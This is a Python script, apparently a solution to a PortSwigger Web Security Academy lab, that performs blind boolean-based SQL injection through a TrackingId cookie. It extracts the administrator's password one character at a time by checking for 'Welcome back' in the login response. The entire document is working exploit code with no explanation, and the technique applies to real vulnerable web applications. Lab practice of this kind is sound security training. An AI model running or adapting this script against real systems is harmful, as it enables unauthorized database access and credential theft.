
import requests
import string

url = "https://0a3500a003ca95ec812e750e00430062.web-security-academy.net/login"

cookies = {
    "session": "cuhVmlarLC4VWV1GLayaIIAUgVo2XjHH",
    "TrackingId": ""
}

data = {
    "csrf": "E2ZxE2njILznVwqcVfQpx2HxWW3b5AMg",
    "username": "XZaxs",
    "password": "sdaSD"
}

characters = string.ascii_lowercase + string.digits

for i in range(1, 21):
    found = False

    for j in characters:

        cookies["TrackingId"] = (
            "US3fBo2KrrO64c2V' AND "
            f"(SELECT SUBSTRING(password,{i},1) "
            "FROM users WHERE username='administrator')="
            f"'{j}"
        )

        response = requests.post(
            url,
            cookies=cookies,
            data=data
        )

        if "Welcome back" in response.text:
            print(f"[+] Position {i}: {j}")
            found = True
            break

    if not found:
        print(f"[-] No character found at position {i}")
        break
